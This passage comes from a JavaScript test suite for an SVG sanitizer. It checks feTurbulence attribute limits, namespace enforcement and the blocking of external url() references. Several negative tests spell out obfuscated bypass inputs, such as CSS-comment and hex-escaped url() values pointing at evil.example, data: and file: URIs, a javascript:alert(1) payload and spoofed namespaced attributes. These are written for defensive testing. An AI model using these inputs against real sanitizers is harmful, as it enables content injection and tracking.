            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency with exponent missing number', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="e2"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency with exponent sign only', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="1e-"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        // --- Positive: baseFrequency comma-wsp separation ---

        it('should accept baseFrequency with comma separator', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05,0.1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '0.05,0.1');
        });

        it('should accept baseFrequency with comma and spaces', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05 , 0.1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '0.05 , 0.1');
        });

        // --- Negative: incorrect commas and separators ---

        it('should remove baseFrequency with double comma', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05,,0.1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency with comma and space comma', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05 , , 0.1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency with three comma-separated components', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.01,0.02,0.03"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        // --- Negative: values out of range ---

        it('should remove baseFrequency at max boundary exceeded', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="64.0001"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove numOctaves at max boundary exceeded', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="32.0001"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should remove empty baseFrequency', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="   "/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should preserve element when invalid attribute is removed', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="999"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const el = resultDoc.getElementsByTagName('feTurbulence')[0];
            assert.isNotNull(el, 'feTurbulence element should exist');
            assert.isFalse(el.hasAttribute('numOctaves'), 'numOctaves attribute should be removed');
        });

        // --- Positive: SVG whitespace (space, tab, CR, LF) accepted ---

        it('should accept baseFrequency with space separator', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05 0.1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '0.05 0.1');
        });

        it('should accept baseFrequency with tab separator', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05\t0.1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '0.05\t0.1');
        });

        it('should accept baseFrequency with CR separator', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05\r0.1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '0.05\r0.1');
        });

        it('should accept baseFrequency with LF separator', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05\n0.1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '0.05\n0.1');
        });

        it('should accept numOctaves surrounded by SVG whitespace', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves=" \t 5 \r\n"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const el = resultDoc.getElementsByTagName('feTurbulence')[0];
            assert.isNotNull(el, 'feTurbulence element should exist');
            assert.isTrue(el.hasAttribute('numOctaves'), 'numOctaves attribute should be kept');
        });

        // --- Negative: Unicode whitespace (NBSP, BOM, VT, FF) rejected ---

        it('should remove baseFrequency with NBSP between components', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05\u00A00.1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency with NBSP before value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="\u00A00.05"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency with NBSP after value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05\u00A0"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove numOctaves with NBSP around value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="\u00A05\u00A0"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should remove numOctaves with BOM before value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="\uFEFF5"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should remove numOctaves with vertical tab around value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="\u000B5\u000B"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should remove numOctaves with form feed around value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="\u000C5\u000C"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should preserve element when invalid whitespace attribute is removed', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="5\u00A0"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const el = resultDoc.getElementsByTagName('feTurbulence')[0];
            assert.isNotNull(el, 'feTurbulence element should exist');
            assert.isFalse(el.hasAttribute('numOctaves'), 'numOctaves attribute should be removed');
        });
    });

    describe('SVG element namespace enforcement', function () {
        const SVG_NS = 'http://www.w3.org/2000/svg';

        function assertElementNS(result, tagName, expectedNS) {
            assert.isTrue(result.valid, 'sanitizeSvgContent should return valid');
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const el = resultDoc.getElementsByTagName(tagName)[0];
            assert.isNotNull(el, tagName + ' element should exist in sanitized result');
            assert.equal(el.namespaceURI, expectedNS, tagName + ' namespaceURI should be ' + expectedNS);
        }

        function assertElementRemoved(result, tagName) {
            assert.isTrue(result.valid, 'sanitizeSvgContent should return valid');
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const els = resultDoc.getElementsByTagName(tagName);
            assert.isTrue(els.length === 0, tagName + ' element should not exist in sanitized result');
        }

        // --- Positive: SVG namespace elements preserved ---

        it('should preserve rect in SVG namespace', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect x="10" y="10" width="50" height="50"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertElementNS(result, 'rect', SVG_NS);
        });

        // --- Negative: elements with wrong namespace removed ---

        it('should remove rect with XHTML namespace', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xhtml="http://www.w3.org/1999/xhtml"><rect xhtml:x="10" xmlns="http://www.w3.org/1999/xhtml"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertElementRemoved(result, 'rect');
        });

        it('should remove linearGradient with wrong namespace', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><defs><linearGradient xmlns="http://www.w3.org/1999/xhtml" id="g"></linearGradient></defs><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assertElementRemoved(result, 'linearGradient');
        });

        it('should remove nested element that switches default namespace to XHTML', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><g><rect xmlns="http://www.w3.org/1999/xhtml" x="10"/></g></svg>';
            const result = sanitizeSvgContent(svg);
            assertElementRemoved(result, 'rect');
        });

        it('should preserve valid SVG element after element with wrong namespace', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect xmlns="http://www.w3.org/1999/xhtml" x="10"/><rect x="20" y="20"/></svg>';
            const result = sanitizeSvgContent(svg);
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const rects = resultDoc.getElementsByTagName('rect');
            assert.equal(rects.length, 1, 'Exactly one rect should remain after namespace filtering');
            assert.equal(rects[0].namespaceURI, SVG_NS, 'Remaining rect should be in SVG namespace');
            assert.equal(rects[0].getAttribute('x'), '20', 'Remaining rect should have x=20');
        });

        // --- Negative: root SVG with wrong namespace rejected ---

        it('should reject root SVG with wrong namespace', function () {
            const svg = '<svg xmlns="http://www.w3.org/1999/xhtml"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isFalse(result.valid);
            assert.include(result.error, 'namespace');
        });

        // --- Negative: attribute namespace spoofing ---

        it('should remove attribute with foreign namespace even if local name matches allowed attribute', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:evil="http://example.com/evil"><rect id="safe" evil:id="spoofed" x="10" y="20"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const rect = resultDoc.getElementsByTagName('rect')[0];
            assert.isNotNull(rect, 'rect element should exist in sanitized result');
            // Allowed local attribute preserved
            assert.isTrue(rect.hasAttribute('id'), 'id attribute should be preserved');
            assert.equal(rect.getAttribute('id'), 'safe', 'id attribute should equal safe');
            assert.equal(rect.getAttribute('x'), '10', 'x attribute should be preserved');
            assert.equal(rect.getAttribute('y'), '20', 'y attribute should be preserved');
            // Foreign-namespaced attribute with matching local name removed
            assert.isFalse(rect.hasAttribute('evil:id'), 'evil:id attribute should be removed');
        });

        it('should preserve regular id attribute without foreign namespace', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect id="safe" x="10" y="20"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const rect = resultDoc.getElementsByTagName('rect')[0];
            assert.isNotNull(rect, 'rect element should exist in sanitized result');
            assert.equal(rect.getAttribute('id'), 'safe', 'id attribute should equal safe');
            assert.equal(rect.getAttribute('x'), '10', 'x attribute should be preserved');
            assert.equal(rect.getAttribute('y'), '20', 'y attribute should be preserved');
        });

        it('should not remove neighboring allowed attributes when foreign-namespaced attribute present', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:evil="http://example.com/evil"><rect id="safe" evil:id="spoofed" x="10" y="20" width="30" height="40"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const rect = resultDoc.getElementsByTagName('rect')[0];
            assert.isNotNull(rect, 'rect element should exist in sanitized result');
            assert.equal(rect.getAttribute('id'), 'safe', 'id attribute should be preserved');
            assert.equal(rect.getAttribute('x'), '10', 'x attribute should be preserved');
            assert.equal(rect.getAttribute('y'), '20', 'y attribute should be preserved');
            assert.equal(rect.getAttribute('width'), '30', 'width attribute should be preserved');
            assert.equal(rect.getAttribute('height'), '40', 'height attribute should be preserved');
        });
    });

    describe('External URL blocking in url() attribute values', function () {
        // Helper: assert that an attribute was removed from the result via DOM parsing
        function assertAttrRemoved(result, attrName) {
            assert.isTrue(result.valid, 'sanitizeSvgContent should return valid');
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const rect = resultDoc.getElementsByTagName('rect')[0];
            assert.isNotNull(rect, 'rect element should exist in sanitized result');
            assert.isFalse(rect.hasAttribute(attrName), attrName + ' attribute should be removed');
        }

        function assertAttrKept(result, attrName, expectedValue) {
            assert.isTrue(result.valid, 'sanitizeSvgContent should return valid');
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const rect = resultDoc.getElementsByTagName('rect')[0];
            assert.isNotNull(rect, 'rect element should exist in sanitized result');
            assert.isTrue(rect.hasAttribute(attrName), attrName + ' attribute should be kept');
            if (expectedValue !== undefined) {
                assert.equal(rect.getAttribute(attrName), expectedValue, attrName + ' should equal ' + expectedValue);
            }
        }

        // --- Positive: safe values preserved ---

        it('should preserve local fragment reference in fill', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#gradient1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'url(#gradient1)');
        });

        it('should preserve local fragment reference with double quotes in fill', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url("#gradient1")\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'url("#gradient1")');
        });

        it('should preserve local fragment reference with single quotes in fill', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(\'#gradient1\')"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'url(\'#gradient1\')');
        });

        it('should preserve plain color values', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="red" stroke="#ff0000" stroke-width="2"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'red');
            assertAttrKept(result, 'stroke', '#ff0000');
        });

        it('should preserve none value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="none" stroke="none"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'none');
            assertAttrKept(result, 'stroke', 'none');
        });

        it('should preserve rgb color value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="rgb(255, 0, 0)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'rgb(255, 0, 0)');
        });

        it('should preserve stroke with local fragment reference', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect stroke="url(#pattern1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'stroke', 'url(#pattern1)');
        });

        it('should preserve marker-end with local fragment reference', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect marker-end="url(#marker1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'marker-end', 'url(#marker1)');
        });

        it('should preserve local fragment reference with CSS comment in url', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u/**/rl(#gradient1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'u/**/rl(#gradient1)');
        });

        it('should preserve local fragment reference with CSS comment before (', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url/**/(#gradient1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'url/**/(#gradient1)');
        });

        it('should preserve local fragment reference with comments and escapes combined', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u/**/\\\\72l(\'#gradient1\')"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'u/**/\\\\72l(\'#gradient1\')');
        });

        // --- Negative: CSS-comment obfuscated external URLs ---

        it('should remove fill with CSS comment between u and rl', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u/**/rl(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS comment between url and (', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url/**/(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS comments between all letters', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u/**/r/**/l(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with uppercase CSS comments between all letters', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="U/**/R/**/L(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS comment and protocol-relative URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u/**/rl(//example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS comment and data URI', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u/**/rl(data:image/svg+xml,...)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with combined CSS comment and escape', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u/* */\\72l(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with combined escape and CSS comment', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72/* */l(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS comment between u and escaped r followed by external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u/**/\\72l(https://evil.example/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with multiple URLs when one has CSS comment bypass', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#local) u/**/rl(https://example.com/ext.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with comment-like text inside quotes not treated as comment', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'u\\72l("https://example.com/a.svg")\'></rect></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should preserve fill with CSS comment sequence inside quoted url', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url("#gradient/*literal*/")\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'url("#gradient/*literal*/")');
        });

        it('should remove fill with unclosed CSS comment', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u/* unclosed rl(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with unclosed url( after CSS comment', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url/* comment */(https://example.com"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove stroke with CSS comment bypass', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect stroke="u/**/rl(https://example.com/pattern.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'stroke');
        });

        it('should remove marker-end with CSS comment bypass', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect marker-end="u/**/rl(https://example.com/marker.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'marker-end');
        });

        // --- Negative: CSS-escape obfuscated external URLs ---

        it('should remove fill with CSS-escaped url and external https URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with uppercase CSS-escaped URL and external https URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="U\\52L(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS-escaped url and external http URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l(http://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS-escaped url and protocol-relative URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l(//example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS-escaped url and data URI', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l(data:image/svg+xml,...)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS-escaped url and javascript URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l(javascript:alert(1))"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS-escaped url and file:// URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l(file:///tmp/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS-escaped url and quoted external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'u\\72l("https://example.com/a.svg")\'></rect></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with unclosed CSS-escaped url', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l(https://example.com"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove stroke with CSS-escaped external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect stroke="u\\72l(https://example.com/pattern.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'stroke');
        });

        it('should remove marker-end with CSS-escaped external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect marker-end="u\\72l(https://example.com/marker.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'marker-end');
        });

        it('should remove fill with escaped scheme and external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l(h\\74tps://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        // --- Negative: CSS whitespace terminators in hex escapes ---

        it('should remove fill with CSS-escaped url using tab terminator', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l\t(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS-escaped url using LF terminator', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l\n(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS-escaped url using CR terminator', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l\r(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS-escaped url using form feed terminator', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l\f(https://example.com/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with CSS-escaped url using space terminator after hex escape', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72 l(https://evil.example/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        // --- Negative: unclosed quotes and brackets ---

        it('should remove fill with unclosed double quote', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url("#local)\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with unclosed single quote', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(\'#local)\'"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with unclosed url(', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(https://example.com"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with external URL and ) inside quotes', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url("https://example.com/a.svg)")\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with parentheses inside quotes', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url("https://example.com/a(b).svg")\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with escaped quotes inside quotes', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'u\\72l("https://example.com/a\\\\"svg")\'></rect></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with escaped backslash inside quotes', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url("https://example.com/a\\\\svg")\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with external URL and ) inside double-quoted URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url("https://example.com/a)b.svg")\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with external URL and ) inside single-quoted URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(\'https://example.com/a)b.svg\')"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        // --- Negative: malformed url() tokens (junk after quoted fragment) ---

        it('should remove fill with quoted fragment followed by junk (double quotes)', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url("#local"junk)\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with quoted fragment followed by junk (single quotes)', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(\'#local\'junk)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with quoted fragment followed by external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url("#local" https://evil.example)\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with unquoted fragment containing nested parens', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#local(foo))"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        // --- Positive: quoted fragment with parentheses inside quotes ---

        it('should preserve fill with parentheses inside quoted fragment', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url("#local(foo)")\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'url("#local(foo)")');
        });

        // --- Negative: multiple URLs ---

        it('should remove fill with local URL followed by external URL', function () {
